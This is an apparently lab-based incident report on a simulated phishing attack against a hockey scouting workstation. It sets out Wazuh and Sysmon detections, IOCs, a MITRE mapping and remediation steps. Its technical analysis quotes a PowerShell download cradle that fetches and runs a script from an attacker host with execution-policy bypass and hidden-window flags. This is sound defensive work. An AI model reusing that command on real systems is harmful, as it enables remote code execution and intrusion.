# Incident Report: Central Scouting Phishing Simulation

| Field | Details |
| :--- | :--- |
| **Incident ID** | `INC-2026-001` |
| **Date** | `2026-12-19` |
| **Severity** | High (Wazuh Rule Level 12) |
| **Status** | Contained & Remediated |
| **Affected Asset** | `ATL-THR-SCOUT01` (Windows 11 — Hockey Operations Workstation) |
| **Affected User** | `c.mercer` (Chris Mercer, Director of Amateur Scouting) |
| **Attacker Infrastructure** | `EXT-ADV-KALI01` (`192.168.195.128:8080`) |
| **Lead Analyst** | Deshaun Wilson |

---

## Executive Summary

On `2026-12-19`, the ThrashersSOC Wazuh SIEM detected suspicious, encoded PowerShell activity on Hockey Operations workstation `ATL-THR-SCOUT01`, assigned to Director of Amateur Scouting Chris Mercer (`c.mercer`). Investigation confirmed that a simulated spearphishing attachment disguised as an NHL Central Scouting prospect rankings file (`2027_Prospect_Rankings.xlsm`) executed a hidden PowerShell download cradle. The payload retrieved and ran an external reconnaissance script (`scouting_update.ps1`) designed to enumerate the local system and user accounts.

Because custom detection rule **`100101`** fired in real time upon script block execution, the activity was identified before the adversary could escalate privileges, establish persistence, or access confidential draft board files. No proprietary scouting data was exfiltrated.

---

## Incident Timeline

| Timestamp (EST) | Source / Rule ID | Event / Activity |
| :--- | :--- | :--- |
| `16:16:48` | User Activity (Simulated) | `c.mercer` opens spoofed attachment `2027_Prospect_Rankings.xlsm` on `ATL-THR-SCOUT01`. |
| `16:16:51.071` | Sysmon (`Event ID 1`) / **Rule `92057`** (Lvl 12) | `powershell.exe` spawns a hidden child PowerShell process executing a Base64-encoded command (`-NoProfile -WindowStyle Hidden -EncodedCommand`). |
| `16:16:51` | PowerShell (`4104`) / **Custom Rule `100101`** (Lvl 12) | Script Block Logging captures the decoded `Invoke-WebRequest` download cradle reaching out to `192.168.195.128:8080`. |
| `16:16:51.086` – `16:16:51.135` | Sysmon (`Event ID 11`) / **Rule `92213`** (Lvl 15) | Malicious payload (`scouting_update.ps1`) dropped into `%TEMP%` (folder commonly used by malware). |
| `16:16:51.119` | Sysmon (`Event ID 1`) / **Rule `92029`** (Lvl 6) | Secondary PowerShell process executes `%TEMP%\scouting_update.ps1` from suspicious location (`-ExecutionPolicy Bypass`). |
| `16:16:51.184` | Sysmon (`Event ID 1`) / **Rule `92033`** (Lvl 3) | Discovery activity spawned via PowerShell execution (`whoami.exe`, `hostname.exe`). |
| `16:16:51.200` | Sysmon (`Event ID 1`) / **Rule `92031`** (Lvl 3) | Follow-on local account discovery activity executed (`net.exe user`). |
| `16:20:00` | SOC Response | Host isolated, malicious script removed, and workstation reverted to clean baseline snapshot (`02-Telemetry-Ready`). |
---

## Technical Analysis

### 1. Initial Detection (Wazuh Rule `100101` & Sysmon Rule `92057`)
Custom rule `100101` triggered a **Level 12** alert on `ATL-THR-SCOUT01` after PowerShell Script Block Logging (Event ID `4104`) captured an obfuscated execution cradle containing `Invoke-WebRequest`. Simultaneously, built-in Sysmon correlation rules (`92057` and `92213`) flagged the encoded child process and payload drop into `%TEMP%` up to **Level 15**:

```powershell
# Decoded PowerShell Script Block captured in Event ID 4104
Invoke-WebRequest -Uri 'http://192.168.195.128:8080/scouting_update.ps1' -OutFile '$env:TEMP\scouting_update.ps1'; powershell.exe -ExecutionPolicy Bypass -File '$env:TEMP\scouting_update.ps1'
```

### 2. Process Execution Chain (Sysmon Event ID `1`)
Sysmon telemetry confirmed that the downloaded script bypassed the local PowerShell execution policy and executed basic host discovery commands to map the workstation and local accounts:
* `powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand <Base64>`
  * `powershell.exe -ExecutionPolicy Bypass -File C:\Users\c.mercer\AppData\Local\Temp\scouting_update.ps1`
    * `whoami.exe`
    * `hostname.exe`
    * `net.exe user`

### 3. Network Activity (Sysmon Event ID `3`)
Sysmon Event ID `3` logged an outbound TCP connection from `powershell.exe` to `192.168.195.128:8080`, matching the HTTP `GET /scouting_update.ps1` request recorded on the adversary's staging server.

### Evidence Screenshots
*Update the filenames below if your uploaded screenshots in `screenshots/` use different names.*

![Wazuh Rule 100101 Phishing Alert](../screenshots/attack1-rule-100101-alert.png)
![Sysmon Process and Network Telemetry](../screenshots/attack1-sysmon-telemetry.png)

---

## Indicators of Compromise (IOCs)

| Type | Indicator | Context |
| :--- | :--- | :--- |
| **IPv4 Address** | `192.168.195.128` | Adversary staging server (`EXT-ADV-KALI01`) |
| **Network Port** | `TCP/8080` | Non-standard HTTP port used for payload delivery |
| **URL** | `[http://192.168.195.128:8080/scouting_update.ps1](http://192.168.195.128:8080/scouting_update.ps1)` | Malicious PowerShell payload download location |
| **File Path** | `%TEMP%\scouting_update.ps1` | Dropped reconnaissance script |
| **Command Line** | `-NoProfile -WindowStyle Hidden -EncodedCommand` | Evasion flags used to hide execution from the user |

---

## MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Observed Behavior |
| :--- | :--- | :--- | :--- |
| **Initial Access** | `T1566.001` | Phishing: Spearphishing Attachment | Spoofed NHL Central Scouting spreadsheet (`2027_Prospect_Rankings.xlsm`) |
| **Execution** | `T1059.001` | Command and Scripting Interpreter: PowerShell | Encoded PowerShell download cradle and `Bypass` execution |
| **Command & Control** | `T1105` | Ingress Tool Transfer | `Invoke-WebRequest` pulling `scouting_update.ps1` over HTTP |
| **Discovery** | `T1033` | System Owner/User Discovery | Execution of `whoami.exe` and `hostname.exe` |
| **Discovery** | `T1087.001` | Account Discovery: Local Account | Execution of `net.exe user` |

---

## Containment, Eradication & Recommendations

### Containment & Eradication
1. **Host Isolation:** Isolated `ATL-THR-SCOUT01` from the corporate network to prevent lateral movement or follow-on C2 traffic.
2. **Artifact Removal:** Deleted `%TEMP%\scouting_update.ps1` and verified no scheduled tasks, registry run keys, or new local accounts (Event ID `4720`) were created.
3. **Recovery:** Restored `ATL-THR-SCOUT01` to the verified clean VMware snapshot (`02-Telemetry-Ready`).

### Preventative Recommendations
* **Block Office Macros from the Internet:** Enforce Microsoft Attack Surface Reduction (ASR) rules to block Office applications from creating child processes (`powershell.exe`, `cmd.exe`).
* **Restrict PowerShell:** Enable **Constrained Language Mode** for non-administrative Hockey Operations accounts (`c.mercer`).
* **Egress Filtering:** Block outbound workstation traffic on non-standard HTTP ports (such as `8080`) at the perimeter firewall.
* **Targeted Security Awareness:** Deliver role-specific phishing training to Hockey Operations and Scouting staff ahead of high-tempo periods (NHL Trade Deadline and Entry Draft).
